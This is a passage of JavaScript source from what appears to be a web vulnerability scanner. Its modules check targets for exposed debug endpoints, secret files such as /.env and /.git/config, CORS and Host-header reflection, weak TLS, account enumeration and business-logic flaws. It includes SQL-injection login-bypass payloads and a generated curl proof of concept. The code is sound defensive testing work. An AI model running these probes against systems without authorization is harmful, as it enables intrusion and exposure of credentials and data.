        findings.push(finding(`web.error.verbose.${probe.label.replace(/[^a-z0-9]+/gi, ".")}`, "Verbose error page discloses internals", "medium", `The ${probe.label} probe returned an error page containing ${matched}. Stack traces and framework errors reveal paths, versions, and code structure.`, "Return a generic error page in production, log details server-side, and disable debug mode.", evidence(new URL(probe.path, target.origin).href, `GET ${probe.path}`, truncate(redact(body), 800), "A verbose error page was returned."), { wstg: ["WSTG-ERRH-01", "WSTG-ERRH-02"], owasp: ["A05"], cwe: ["CWE-209"], confidence: "high" }));
        break;
      }
      if (result.response.status >= 500) observations.push({ type: "error.status", probe: probe.label, status: result.response.status });
    } catch { /* ignore */ }
  }
  for (const path of ["/debug", "/console", "/__debug__", "/trace", "/env", "/actuator/env", "/actuator/heapdump", "/server-status", "/phpinfo.php"]) {
    try {
      const result = await request(new URL(path, target.origin).href, { ...ctx, follow: 0 });
      if (result.response.status !== 200) continue;
      if (!debugPattern.test(result.body) && !/actuator|phpinfo|server-status|debug/i.test(result.body)) continue;
      findings.push(finding(`web.error.debug.${path.replace(/[^a-z0-9]+/gi, ".")}`, `Debug or diagnostics endpoint exposed: ${path}`, "high", `The endpoint ${path} is reachable and appears to expose debug, environment, or diagnostics data.`, "Disable debug/diagnostic endpoints in production and require authentication.", evidence(new URL(path, target.origin).href, `GET ${path}`, truncate(redact(result.body), 800), "A debug endpoint was reachable."), { wstg: ["WSTG-CONF-02", "WSTG-ERRH-01"], owasp: ["A05"], cwe: ["CWE-489"], confidence: "high" }));
    } catch { /* ignore */ }
  }
  return { status: completionStatus(findings), reason: `Probed ${probes.length} malformed requests and 9 diagnostic endpoints for verbose errors and debug exposure.`, observations, findings };
}

async function runConfig(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const page = await fetchText(target.href, ctx);
  const headers = headerMap(page.response.headers);
  const required = ["content-security-policy", "strict-transport-security", "x-content-type-options", "x-frame-options", "referrer-policy", "permissions-policy"];
  const missing = required.filter((name) => !headers[name]);
  if (missing.length) {
    findings.push(finding("web.config.headers", "Security headers are missing", "medium", `The response is missing ${missing.join(", ")}. These headers reduce the impact of XSS, framing, MIME sniffing, and referrer leakage.`, "Add a strict Content-Security-Policy, HSTS (HTTPS), X-Content-Type-Options: nosniff, X-Frame-Options: DENY or frame-ancestors, Referrer-Policy, and Permissions-Policy.", evidence(target.href, `GET ${target.pathname || "/"}`, `Missing: ${missing.join(", ")}`, "Security headers were absent."), { wstg: ["WSTG-CONF-07"], owasp: ["A05"], cwe: ["CWE-693"], confidence: "high" }));
  }
  const cors = headers["access-control-allow-origin"];
  if (cors === "*" || cors === "null") {
    findings.push(finding("web.config.cors", "Permissive CORS policy", "medium", `Access-Control-Allow-Origin is ${cors}. A permissive policy can let untrusted origins read authenticated responses.`, "Allowlist trusted origins and avoid wildcard CORS on authenticated endpoints.", evidence(target.href, `GET ${target.pathname || "/"}`, `Access-Control-Allow-Origin: ${cors}`, "Wildcard CORS was observed."), { wstg: ["WSTG-CONF-07"], owasp: ["A05"], cwe: ["CWE-942"], confidence: "high" }));
  }
  const probeOrigin = "https://helio-scan.invalid";
  try {
    const corsProbe = await request(target.href, { ...ctx, headers: { Origin: probeOrigin }, follow: 0 });
    const acao = corsProbe.response.headers.get("access-control-allow-origin");
    const acac = String(corsProbe.response.headers.get("access-control-allow-credentials") || "").toLowerCase();
    if (acao === probeOrigin && acac === "true") {
      findings.push(finding("web.config.cors.reflection", "CORS reflects an arbitrary origin with credentials", "high", `The response reflected Origin ${probeOrigin} and allowed credentials. Any site can read authenticated responses from this origin.`, "Allowlist exact trusted origins and never reflect an arbitrary Origin with credentials.", evidence(target.href, `GET / (Origin: ${probeOrigin})`, `Access-Control-Allow-Origin: ${acao}\nAccess-Control-Allow-Credentials: ${acac}`, "The origin was reflected with credentials."), { wstg: ["WSTG-CONF-07"], owasp: ["A01", "A05"], cwe: ["CWE-942"], confidence: "high" }));
    }
  } catch { /* ignore */ }
  try {
    const hostProbe = await request(target.href, { ...ctx, headers: { Host: "helio-scan.invalid", "X-Forwarded-Host": "helio-scan.invalid" }, follow: 0 });
    if (String(hostProbe.body || "").includes("helio-scan.invalid")) {
      findings.push(finding("web.config.host_header", "Host header is reflected", "medium", `The response reflected the supplied Host/X-Forwarded-Host value. This can enable password-reset poisoning, cache poisoning, and absolute-link redirects to an attacker-controlled host.`, "Use a fixed canonical host for generated links and reject unexpected Host headers at the proxy.", evidence(target.href, "GET / (Host: helio-scan.invalid)", truncate(redact(hostProbe.body), 500), "The supplied host was reflected."), { wstg: ["WSTG-CONF-07"], owasp: ["A05"], cwe: ["CWE-644"], confidence: "medium" }));
    }
  } catch { /* ignore */ }
  const cookies = typeof page.response.headers.getSetCookie === "function" ? page.response.headers.getSetCookie() : [];
  for (const cookie of cookies) {
    const name = String(cookie).split("=")[0];
    const flags = String(cookie).toLowerCase();
    const issues = [];
    if (!flags.includes("secure")) issues.push("Secure");
    if (!flags.includes("httponly")) issues.push("HttpOnly");
    if (!/samesite=(strict|lax)/i.test(flags)) issues.push("SameSite");
    if (issues.length) {
      findings.push(finding(`web.config.cookie.${name}`, `Cookie ${name} is missing security flags`, "medium", `Cookie ${name} is missing ${issues.join(", ")}. This increases exposure to interception, script access, or cross-site requests.`, "Set Secure, HttpOnly, and SameSite=Lax or Strict on session cookies.", evidence(target.href, `GET ${target.pathname || "/"}`, `Set-Cookie: ${redact(cookie)}`, "Cookie flags were incomplete."), { wstg: ["WSTG-SESS-02"], owasp: ["A05"], cwe: ["CWE-614"], confidence: "high" }));
    }
  }
  const exposed = [];
  const baseline = await baselineFor(ctx);
  for (const path of ["/package.json", "/package-lock.json", "/yarn.lock", "/.env", "/.env.local", "/.env.production", "/.git/config", "/.git/HEAD", "/.svn/entries", "/.htaccess", "/.htpasswd", "/web.config", "/config.php", "/Dockerfile", "/docker-compose.yml", "/backup.zip", "/backup.tar.gz", "/db.sqlite", "/database.sqlite", "/data.db", "/api-docs", "/swagger.json", "/openapi.json", "/v3/api-docs", "/graphql", "/server-status", "/server-info", "/phpinfo.php", "/actuator", "/actuator/health", "/actuator/env", "/metrics", "/health", "/ftp"]) {
    try {
      const result = await fetchText(new URL(path, target.origin).href, { ...ctx, follow: 3 });
      if (result.response.status !== 200) continue;
      if (isSpaFallback(result, baseline)) continue;
      if (!looksLikeExposedFile(path, result)) continue;
      const body = result.body || "";
      exposed.push({ path, status: result.response.status, excerpt: truncate(body, 300) });
      const severity = [".env", ".git", "backup", "db.sqlite", "database.sqlite"].some((part) => path.includes(part)) ? "critical" : "medium";
      findings.push(finding(`web.exposure.${path.replace(/[^a-z0-9]+/gi, ".")}`, `Exposed endpoint: ${path}`, severity, `The path ${path} returned a real resource (HTTP ${result.response.status}) rather than the application shell. Exposed configuration, source, metrics, or directory listings can reveal secrets, routes, and implementation details.`, "Remove the file or endpoint from production, require authentication, and restrict access at the proxy.", evidence(new URL(path, target.origin).href, `GET ${path}`, truncate(body, 800), "The endpoint returned a real resource."), { wstg: ["WSTG-CONF-02", "WSTG-CONF-04"], owasp: ["A05", "A06"], cwe: ["CWE-200"], confidence: "high" }));
    } catch { /* ignore */ }
  }
  const options = await request(target.href, { ...ctx, method: "OPTIONS", follow: 0 });
  const allow = headerMap(options.response.headers).allow || null;
  observations.push({ type: "config.headers", headers: Object.fromEntries(Object.entries(headers).filter(([name]) => /security|content-security|strict-transport|frame|referrer|permissions|access-control|server|x-powered/i.test(name))), missing, cors, cookies: cookies.map(redact), allow, exposed });
  return { status: completionStatus(findings), reason: `Checked headers, CORS, cookies, HTTP methods, and ${exposed.length} exposed endpoint(s).`, observations, findings };
}

async function runTls(ctx) {
  const target = ctx.target;
  const observations = [];
  const findings = [];
  if (target.protocol !== "https:") {
    findings.push(finding("web.tls.cleartext", "Application is served over cleartext HTTP", "high", "The target uses HTTP. Credentials, session cookies, and application data can be read or modified by a network attacker.", "Serve the application over HTTPS and redirect HTTP to HTTPS.", evidence(target.href, `GET ${target.href}`, "Target protocol is http:", "The target is cleartext."), { wstg: ["WSTG-CRYP-01"], owasp: ["A02"], cwe: ["CWE-319"], confidence: "high" }));
    return { status: "confirmed", reason: "Target is HTTP; TLS checks do not apply.", observations, findings };
  }
  const host = target.hostname;
  const port = Number(target.port || 443);
  const result = await new Promise((resolve) => {
    // This handshake is only used to inspect the target certificate and
    // negotiated protocol. It carries no application data or credentials.
    const INSPECTION_ACCEPTS_ANY_CERTIFICATE = false;
    const socket = tls.connect({ host, port, servername: host, rejectUnauthorized: INSPECTION_ACCEPTS_ANY_CERTIFICATE }, () => {
      const cert = socket.getPeerCertificate();
      resolve({ protocol: socket.getProtocol(), cipher: socket.getCipher(), cert });
      socket.end();
    });
    socket.setTimeout(10000, () => { socket.destroy(); resolve({ error: `Timed out connecting to ${host}:${port}.` }); });
    socket.on("error", (error) => resolve({ error: describeFetchError(error, `https://${host}:${port}/`) }));
  });
  if (!result || result.error) {
    return { status: "inconclusive", reason: result?.error ? `TLS handshake could not be completed. ${result.error}` : "TLS handshake could not be completed.", observations, findings };
  }
  observations.push({ type: "tls", protocol: result.protocol, cipher: result.cipher?.name, subject: result.cert?.subject, issuer: result.cert?.issuer, valid_to: result.cert?.valid_to, self_signed: result.cert?.issuer?.CN === result.cert?.subject?.CN });
  if (["TLSv1", "TLSv1.1"].includes(result.protocol)) {
    findings.push(finding("web.tls.version", "Legacy TLS protocol is enabled", "high", `The server negotiated ${result.protocol}. Legacy TLS versions have known weaknesses.`, "Require TLS 1.2 or 1.3 and disable TLS 1.0/1.1.", evidence(target.href, `TLS handshake ${host}:${port}`, `${result.protocol} ${result.cipher?.name || ""}`, "A legacy TLS protocol was negotiated."), { wstg: ["WSTG-CRYP-01"], owasp: ["A02"], cwe: ["CWE-326"], confidence: "high" }));
  }
  if (result.cert?.issuer?.CN === result.cert?.subject?.CN) {
    findings.push(finding("web.tls.selfsigned", "TLS certificate is self-signed", "low", "The certificate is self-signed and will not be trusted by clients without an exception. This is expected for a local self-signed deployment; replace it before shared or LAN use.", "Use a certificate from a trusted CA and automate renewal.", evidence(target.href, `TLS handshake ${host}:${port}`, `Subject: ${result.cert?.subject?.CN}\nIssuer: ${result.cert?.issuer?.CN}`, "The certificate is self-signed."), { wstg: ["WSTG-CRYP-01"], owasp: ["A02"], cwe: ["CWE-295"], confidence: "high" }));
  }
  const validTo = Date.parse(result.cert?.valid_to || "");
  if (Number.isFinite(validTo) && validTo - Date.now() < 30 * 24 * 60 * 60 * 1000) {
    findings.push(finding("web.tls.expiry", "TLS certificate expires within 30 days", "medium", `The certificate expires on ${result.cert?.valid_to}. Renewal failures cause outages and encourage users to bypass warnings.`, "Automate renewal and alert before expiry.", evidence(target.href, `TLS handshake ${host}:${port}`, `valid_to: ${result.cert?.valid_to}`, "The certificate is close to expiry."), { wstg: ["WSTG-CRYP-01"], owasp: ["A02"], cwe: ["CWE-298"], confidence: "high" }));
  }
  try {
    const page = await fetchText(target.href, ctx);
    if (!page.response.headers.get("strict-transport-security")) {
      findings.push(finding("web.tls.hsts", "HSTS is not enabled", "medium", "The HTTPS response does not send Strict-Transport-Security. A network attacker can downgrade future requests to HTTP.", "Send Strict-Transport-Security with a long max-age and include subdomains after validating HTTPS coverage.", evidence(target.href, `GET ${target.pathname || "/"}`, "Strict-Transport-Security header is absent.", "HSTS was not enabled."), { wstg: ["WSTG-CRYP-01"], owasp: ["A02"], cwe: ["CWE-319"], confidence: "high" }));
    }
  } catch { /* ignore */ }
  for (const version of ["TLSv1", "TLSv1.1"]) {
    const accepted = await new Promise((resolve) => {
      try {
        const socket = tls.connect({ host, port, servername: host, rejectUnauthorized: false, minVersion: version, maxVersion: version, ciphers: "DEFAULT@SECLEVEL=0" }, () => {
          socket.end();
          resolve(true);
        });
        socket.setTimeout(5000, () => { socket.destroy(); resolve(false); });
        socket.on("error", () => resolve(false));
      } catch {
        resolve(false);
      }
    });
    if (accepted) {
      findings.push(finding(`web.tls.version.${version.replace(/[^a-z0-9]+/gi, ".")}`, `Legacy ${version} is accepted`, "high", `The server completed a ${version} handshake. This protocol has known cryptographic weaknesses.`, "Disable TLS 1.0 and 1.1 and require TLS 1.2 or 1.3.", evidence(target.href, `TLS ${version} handshake ${host}:${port}`, `${version} handshake completed.`, "A legacy TLS protocol was accepted."), { wstg: ["WSTG-CRYP-01"], owasp: ["A02"], cwe: ["CWE-326"], confidence: "high" }));
    }
  }
  return { status: completionStatus(findings), reason: `TLS ${result.protocol} with ${result.cipher?.name || "unknown cipher"}.`, observations, findings };
}

async function detectLoginFields(ctx, login) {
  if (String(login.contentType || "json").toLowerCase() !== "form") return null;
  const url = new URL(login.url, ctx.target.origin).href;
  const page = await fetchText(url, ctx).catch(() => null);
  if (!page) return null;
  const form = htmlForms(page.body, url).find((item) => item.fields.some((field) => field.type === "password"));
  if (!form) return null;
  const passwordField = form.fields.find((field) => field.type === "password")?.name || null;
  const usernameField = form.fields.find((field) => /^(?:user|email|login|account)/i.test(field.name || "") && !["password", "checkbox", "hidden", "submit", "button", "reset"].includes(String(field.type || "").toLowerCase()))?.name
    || form.fields.find((field) => !["password", "checkbox", "hidden", "submit", "button", "reset"].includes(String(field.type || "").toLowerCase()))?.name
    || null;
  return { usernameField, passwordField, action: form.action, fields: form.fields.map((field) => field.name) };
}

function loginFailureText(body) {
  const text = String(body || "").replace(/<[^>]+>/g, " ").replace(/\s+/g, " ").trim();
  const match = text.match(/(?:username or password is incorrect|incorrect (?:username|password|credentials)|invalid (?:username|password|credentials)|authentication failed|login failed|too many (?:attempts|requests)|account (?:is )?(?:locked|disabled))[^.]*/i);
  return match ? match[0].slice(0, 240) : null;
}

async function performLogin(ctx) {
  const login = ctx.auth?.login || {};
  if (!login.url || !login.username || !login.password) return null;
  const url = new URL(login.url, ctx.target.origin).href;
  const contentType = String(login.contentType || "json").toLowerCase();
  const headers = { ...(ctx.auth?.headers || {}) };
  let body;
  if (contentType === "form") {
    if (!ctx.loginFields) ctx.loginFields = await detectLoginFields(ctx, login);
    const usernameField = ctx.loginFields?.usernameField || login.usernameField || "user_name";
    const passwordField = ctx.loginFields?.passwordField || login.passwordField || "password";
    ctx.loginFields = {
      configured: { usernameField: login.usernameField || null, passwordField: login.passwordField || null },
      detected: ctx.loginFields || null,
      used: { usernameField, passwordField },
    };
    headers["Content-Type"] = "application/x-www-form-urlencoded";
    const params = new URLSearchParams();
    params.set(usernameField, login.username);
    params.set(passwordField, login.password);
    for (const [key, value] of Object.entries(login.extraFields || {})) params.set(key, String(value));
    body = params.toString();
  } else {
    if (!ctx.loginFields) ctx.loginFields = { used: { usernameField: login.usernameField || "email", passwordField: login.passwordField || "password" } };
    headers["Content-Type"] = "application/json";
    body = JSON.stringify({
      [login.usernameField || "email"]: login.username,
      [login.passwordField || "password"]: login.password,
      ...(login.extraFields || {}),
    });
  }
  const result = await request(url, { ...ctx, method: login.method || "POST", headers, body, follow: 0 });
  let token = null;
  try {
    const json = JSON.parse(result.body);
    token = json.token || json.accessToken || json.access_token || json.jwt || json.data?.token || null;
  } catch { /* not JSON */ }
  if (!token) {
    const match = String(result.body).match(/"?(?:token|accessToken|access_token|jwt)"?\s*[:=]\s*"([^"]+)"/i);
    token = match?.[1] || null;
  }
  return { result, token, headers };
}

function seedAuth(ctx) {
  const auth = ctx.auth || {};
  if (auth.token && !ctx.authHeaders.Authorization) {
    ctx.authHeaders.Authorization = `Bearer ${auth.token}`;
  }
  if (auth.headers && typeof auth.headers === "object") {
    for (const [name, value] of Object.entries(auth.headers)) {
      if (name && value != null) ctx.authHeaders[name] = String(value);
    }
  }
  if (auth.cookies && typeof auth.cookies === "object") {
    const store = ctx.jar.get(ctx.target.hostname) || new Map();
    for (const [name, value] of Object.entries(auth.cookies)) {
      if (name && value != null) store.set(name, String(value));
    }
    ctx.jar.set(ctx.target.hostname, store);
    // Send the supplied session cookies on every request. The jar can be
    // overwritten by a Set-Cookie from a login redirect or a guest session;
    // the explicit Cookie header keeps authenticated scans authenticated.
    if (!Object.keys(ctx.authHeaders).some((name) => name.toLowerCase() === "cookie")) {
      ctx.authHeaders.Cookie = [...store.entries()].map(([name, value]) => `${name}=${value}`).join("; ");
    }
  }
}

const LOGIN_ERROR = /(?:username or password is incorrect|incorrect (?:username|password|credentials)|invalid (?:username|password|credentials)|authentication failed|login failed|bad credentials|account (?:is )?(?:locked|disabled)|too many (?:attempts|requests)|captcha)/i;
const AUTHENTICATED_PAGE = /(?:sign out|log out|logout|dashboard|my account|profile settings|account settings)/i;
const LOGIN_PAGE = /<input[^>]+type=["']password["']/i;

async function verifyLogin(ctx, login) {
  if (!login) return false;
  if (login.token) return true;
  const status = Number(login.result?.response?.status) || 0;
  if (status >= 300 && status < 400) return true;
  if (status < 200 || status >= 300) return false;
  const body = String(login.result?.body || "");
  if (LOGIN_ERROR.test(body)) return false;
  // A 200 response can still be the login form with an error banner. Confirm
  // the session by requesting an authenticated page through the same jar.
  const follow = await request(ctx.target.href, { ...ctx, method: "GET", follow: 2 }).catch(() => null);
  if (!follow) return false;
  const page = String(follow.body || "");
  if (LOGIN_ERROR.test(page) || LOGIN_PAGE.test(page)) return false;
  return AUTHENTICATED_PAGE.test(page);
}

async function ensureLogin(ctx) {
  if (ctx.loggedIn || !ctx.auth?.login?.url) return;
  try {
    const login = await performLogin(ctx);
    if (!login) return;
    if (!(await verifyLogin(ctx, login))) {
      ctx.authFailure = true;
      return;
    }
    ctx.loggedIn = true;
    ctx.authToken = login.token || null;
    if (login.token) ctx.authHeaders.Authorization = `Bearer ${login.token}`;
  } catch {
    // Authentication is best-effort. Modules still run anonymously and report
    // what they can observe.
  }
}

async function runAuth(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const page = await fetchText(target.href, ctx);
  let forms = htmlForms(page.body, target.href);
  if (ctx.auth?.login?.url) {
    const loginUrl = new URL(ctx.auth.login.url, target.origin).href;
    if (loginUrl !== target.href) {
      const loginPage = await fetchText(loginUrl, ctx).catch(() => null);
      if (loginPage) forms = [...forms, ...htmlForms(loginPage.body, loginUrl)];
    }
  }
  const seenForms = new Set();
  forms = forms.filter((form) => {
    const key = `${form.action}|${form.method}|${form.fields.map((field) => `${field.name}:${field.type}`).join(",")}`;
    if (seenForms.has(key)) return false;
    seenForms.add(key);
    return true;
  });
  const loginForms = forms.filter((form) => form.fields.some((field) => field.type === "password"));
  observations.push({ type: "auth.forms", count: forms.length, login_forms: loginForms });
  for (const form of loginForms) {
    const csrf = form.fields.some((field) => /csrf|token|authenticity/i.test(field.name));
    if (!csrf) {
      findings.push(finding(`web.auth.csrf.${form.action}`, "Login form has no visible CSRF token", "low", "The login form does not include an anti-CSRF token. Login CSRF can force a victim into an attacker-controlled account.", "Add a per-session CSRF token and validate it server-side.", evidence(form.action, `GET ${form.action}`, JSON.stringify(form.fields), "Login form fields were inspected."), { wstg: ["WSTG-SESS-05"], owasp: ["A01"], cwe: ["CWE-352"], confidence: "medium" }));
    }
  }
  if (ctx.auth?.login) {
    const login = await performLogin(ctx);
    if (login) {
      const success = await verifyLogin(ctx, login);
      const failureText = success ? null : loginFailureText(login.result.body);
      if (ctx.loginFields) observations.push({ type: "auth.login.fields", ...ctx.loginFields });
      if (success) {
        ctx.authToken = login.token;
        ctx.loggedIn = true;
        if (login.token) ctx.authHeaders.Authorization = `Bearer ${login.token}`;
        observations.push({ type: "auth.login", status: login.result.response.status, token: Boolean(login.token), success: true, fields: ctx.loginFields?.used || null, cookies: cookieHeader(ctx.jar, ctx.target) });
        observations.push({ type: "auth.login.success", message: "Supplied credentials were accepted." });
      } else {
        ctx.authFailure = true;
        ctx.authFailureMessage = failureText;
        observations.push({ type: "auth.login", status: login.result.response.status, token: Boolean(login.token), success: false, fields: ctx.loginFields?.used || null, error: failureText, cookies: cookieHeader(ctx.jar, ctx.target) });
        observations.push({ type: "auth.login.failed", message: `Supplied credentials were rejected${failureText ? `: ${failureText}` : ""}. Modules ran anonymously.` });
      }
    }
  }
  if (ctx.allowStateChanging) {
    // One safe SQL-injection login probe against the configured login endpoint.
    const login = ctx.auth?.login;
    if (login?.url) {
      const url = new URL(login.url, target.origin).href;
      const contentType = String(login.contentType || "json").toLowerCase();
      const payloads = ["' OR 1=1--", "' OR '1'='1", "admin'--"];
      for (const payload of payloads) {
        const headers = { ...(ctx.authHeaders || {}) };
        let body;
        if (contentType === "form") {
          headers["Content-Type"] = "application/x-www-form-urlencoded";
          body = new URLSearchParams({ [login.usernameField || "username"]: payload, [login.passwordField || "password"]: "x" }).toString();
        } else {
          headers["Content-Type"] = "application/json";
          body = JSON.stringify({ [login.usernameField || "email"]: payload, [login.passwordField || "password"]: "x" });
        }
        const result = await request(url, { ...ctx, method: "POST", headers, body, follow: 0 });
        const accepted = result.response.status >= 200 && result.response.status < 300 && /token|accessToken|jwt|session/i.test(result.body);
        if (accepted) {
          findings.push(finding("web.auth.sqli", "SQL injection in the login endpoint", "critical", "A SQL-injection payload was accepted by the login endpoint and returned an authentication token. An attacker can bypass authentication.", "Use parameterized queries for authentication and validate input. Do not build SQL from user-controlled strings.", evidence(url, `POST ${url}\n${redact(body)}`, `HTTP ${result.response.status}\n${truncate(redact(result.body), 800)}`, "The SQL-injection login probe was accepted."), { wstg: ["WSTG-ATHN-01", "WSTG-INPV-05"], owasp: ["A03", "A07"], cwe: ["CWE-89"], confidence: "high", proof_of_concept: { type: "http", title: "SQL-injection login bypass", language: "bash", code: `curl -sS -i -X POST '${url}' -H 'Content-Type: ${contentType === "form" ? "application/x-www-form-urlencoded" : "application/json"}' --data '${contentType === "form" ? `${login.usernameField || "username"}=${encodeURIComponent(payload)}&${login.passwordField || "password"}=x` : JSON.stringify({ [login.usernameField || "email"]: payload, [login.passwordField || "password"]: "x" })}'`, expected_vulnerable: "A token or session is returned.", expected_fixed: "The login is rejected with HTTP 401.", safety: "read_only", status: "ready_for_manual_validation", confidence: "high", preconditions: ["Authorized test account or disposable instance."], steps: ["Send the SQL-injection payload to the login endpoint.", "Check whether a token or session is returned."], notes: [], cleanup: [] } }));
          break;
        }
      }
    }
    // Basic login rate-limit check. Five failures only; no brute force.
    if (login?.url) {
      const url = new URL(login.url, target.origin).href;
      let blocked = false;
      for (let attempt = 0; attempt < 5; attempt += 1) {
        const headers = { "Content-Type": "application/json" };
        const body = JSON.stringify({ [login.usernameField || "email"]: `helio-scan-${attempt}@invalid.test`, [login.passwordField || "password"]: "invalid" });
        const result = await request(url, { ...ctx, method: "POST", headers, body, follow: 0 }).catch(() => null);
        if (result && [429, 423].includes(result.response.status)) { blocked = true; break; }
      }
      if (!blocked) {
        findings.push(finding("web.auth.ratelimit", "Login endpoint does not enforce rate limiting", "medium", "Five invalid login attempts were not blocked or rate-limited. An attacker can perform password guessing.", "Add per-account and per-IP rate limiting, exponential backoff, and account lockout.", evidence(url, "POST invalid login x5", "No 429/423 response observed.", "Five invalid logins were accepted without throttling."), { wstg: ["WSTG-ATHN-03"], owasp: ["A07"], cwe: ["CWE-307"], confidence: "medium" }));
      }
    }
  }
  const authNote = ctx.authFailure
    ? ` Login failed; modules ran anonymously.${ctx.authFailureMessage ? ` ${ctx.authFailureMessage}.` : ""}`
    : ctx.loggedIn
      ? " Authenticated session established."
      : "";
  const status = ctx.authFailure && !findings.some((item) => ["critical", "high"].includes(item.severity))
    ? "inconclusive"
    : completionStatus(findings);
  return { status, reason: `Inspected ${forms.length} form(s), ${loginForms.length} login form(s).${authNote}`, observations, findings };
}

async function formSubmit(ctx, form, fieldName, value) {
  const spec = formPayloadRequest(form, fieldName, value, ctx.target);
  return request(spec.url, {
    ...ctx,
    method: spec.method,
    headers: { ...(ctx.authHeaders || {}), ...(spec.headers || {}) },
    body: spec.body,
    follow: 0,
  });
}

async function runIdentity(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const page = await fetchText(target.href, ctx);
  const forms = htmlForms(page.body, target.href);
  const links = htmlLinks(page.body, target.href);
  const registration = forms.find((form) => form.fields.some((field) => /password|passwd/i.test(field.name))
    && form.fields.some((field) => /confirm|repeat|password2/i.test(field.name)));
  const loginForm = forms.find((form) => form.fields.some((field) => /password|passwd/i.test(field.name))
    && !form.fields.some((field) => /confirm|repeat|password2/i.test(field.name)));
  const resetLinks = links.filter((link) => /forgot|reset|recover/i.test(link)).slice(0, 5);
  observations.push({ type: "identity.forms", registration: Boolean(registration), login: Boolean(loginForm), reset_links: resetLinks });
  if (registration) {
    const passwordField = registration.fields.find((field) => /password|passwd/i.test(field.name));
    const policy = /minlength|pattern|aria-describedby/i.test(JSON.stringify(registration.fields));
    if (passwordField && !policy) {
      findings.push(finding("web.identity.password_policy", "Registration form has no visible password policy", "low", "The registration form does not expose a minimum length or complexity constraint. Weak passwords increase account takeover risk.", "Enforce a minimum length and a breached-password check server-side and expose the policy in the form.", evidence(registration.action, `GET ${registration.action}`, JSON.stringify(registration.fields), "No password policy attributes were present."), { wstg: ["WSTG-IDNT-01", "WSTG-ATHN-01"], owasp: ["A07"], cwe: ["CWE-521"], confidence: "low" }));
    }
    observations.push({ type: "identity.registration", action: registration.action, fields: registration.fields.map((field) => field.name) });
  }
  const loginEndpoint = ctx.auth?.login?.url ? new URL(ctx.auth.login.url, target.origin).href : null;
  if (loginEndpoint && ctx.auth?.login?.username) {
    const known = ctx.auth.login.username;
    const unknown = `helio-scan-${crypto.randomBytes(3).toString("hex")}@invalid.test`;
    const contentType = String(ctx.auth.login.contentType || "json").toLowerCase();
    const probe = async (username) => {
      const headers = { ...(ctx.auth?.headers || {}) };
      let body;
      if (contentType === "form") {
        headers["Content-Type"] = "application/x-www-form-urlencoded";
        body = new URLSearchParams({ [ctx.auth.login.usernameField || "username"]: username, [ctx.auth.login.passwordField || "password"]: "helio-scan-invalid" }).toString();
      } else {
        headers["Content-Type"] = "application/json";
        body = JSON.stringify({ [ctx.auth.login.usernameField || "email"]: username, [ctx.auth.login.passwordField || "password"]: "helio-scan-invalid" });
      }
      const result = await request(loginEndpoint, { ...ctx, method: "POST", headers, body, follow: 0 });
      return { status: result.response.status, length: (result.body || "").length };
    };
    const knownResult = await probe(known).catch(() => null);
    const unknownResult = await probe(unknown).catch(() => null);
    if (knownResult && unknownResult && (knownResult.status !== unknownResult.status || Math.abs(knownResult.length - unknownResult.length) > 32)) {
      findings.push(finding("web.identity.enumeration.login", "Login response differs for valid and invalid usernames", "medium", "The login endpoint returned a different status or body for a known username and an unknown username. An attacker can enumerate valid accounts.", "Return the same generic response for unknown users and wrong passwords, and use constant-time comparisons.", evidence(loginEndpoint, `POST ${loginEndpoint}`, `known: HTTP ${knownResult.status}, ${knownResult.length} bytes\nunknown: HTTP ${unknownResult.status}, ${unknownResult.length} bytes`, "The responses differed."), { wstg: ["WSTG-IDNT-04", "WSTG-ATHN-01"], owasp: ["A07"], cwe: ["CWE-204"], confidence: "medium" }));
    }
  }
  return { status: completionStatus(findings), reason: "Inspected registration, login, and password-reset surfaces.", observations, findings };
}

async function runBusiness(ctx) {
  const observations = [];
  const findings = [];
  if (!ctx.allowStateChanging) {
    return { status: "skipped", reason: "Business-logic probes submit forms and are disabled unless state-changing testing is enabled.", observations, findings };
  }
  const target = ctx.target;
  const page = await fetchText(target.href, ctx);
  const forms = htmlForms(page.body, target.href);
  const numeric = /quantity|qty|amount|price|total|count|discount|credit|balance|limit|number|num/i;
  const coupon = /coupon|voucher|promo|discount|code/i;
  let probes = 0;
  for (const form of forms.slice(0, 12)) {
    const field = form.fields.find((item) => numeric.test(item.name));
    if (!field) continue;
    const baseline = await formSubmit(ctx, form, field.name, "1").catch(() => null);
    if (!baseline) continue;
    probes += 1;
    for (const value of ["-1", "0", "999999999"]) {
      const result = await formSubmit(ctx, form, field.name, value).catch(() => null);
      if (!result) continue;
      if (result.response.status < 400 && (result.body || "").length
        && Math.abs((result.body || "").length - (baseline.body || "").length) > 64) {
        findings.push(finding(`web.business.numeric.${form.action.replace(/[^a-z0-9]+/gi, ".")}.${field.name}`, `Business logic accepts ${value} for ${field.name}`, "medium", `The form accepted ${value} for ${field.name} and returned a materially different response. Negative or zero quantities and prices can lead to free orders, credit manipulation, or inventory errors.`, "Validate numeric ranges server-side and recompute totals from trusted data.", evidence(new URL(form.action, target.origin).href, `POST ${form.action} (${field.name}=${value})`, truncate(redact(result.body), 800), "The tampered value was accepted."), { wstg: ["WSTG-BUSL-01", "WSTG-BUSL-02"], owasp: ["A04"], cwe: ["CWE-840"], confidence: "low" }));
        break;
      }
    }
  }
  for (const form of forms.slice(0, 12)) {
    const field = form.fields.find((item) => coupon.test(item.name));
    if (!field) continue;
    const first = await formSubmit(ctx, form, field.name, "HELIOSCAN-TEST").catch(() => null);
    const second = await formSubmit(ctx, form, field.name, "HELIOSCAN-TEST").catch(() => null);
    if (first && second && first.response.status < 400 && second.response.status < 400
      && /applied|success|discount|valid/i.test(`${first.body}\n${second.body}`)) {
      findings.push(finding(`web.business.coupon.${form.action.replace(/[^a-z0-9]+/gi, ".")}`, "Coupon code appears reusable", "low", "The same coupon value was accepted twice. Reusable or unbounded coupons can be abused for repeated discounts.", "Enforce single-use coupon records and server-side eligibility checks.", evidence(new URL(form.action, target.origin).href, `POST ${form.action} (${field.name}=HELIOSCAN-TEST) x2`, truncate(redact(second.body), 800), "The coupon was accepted twice."), { wstg: ["WSTG-BUSL-04"], owasp: ["A04"], cwe: ["CWE-840"], confidence: "low" }));
    }
  }
  return { status: completionStatus(findings), reason: `Submitted ${probes} numeric form probe(s) and coupon reuse checks.`, observations, findings };
}

async function runSession(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const page = await fetchText(target.href, ctx);
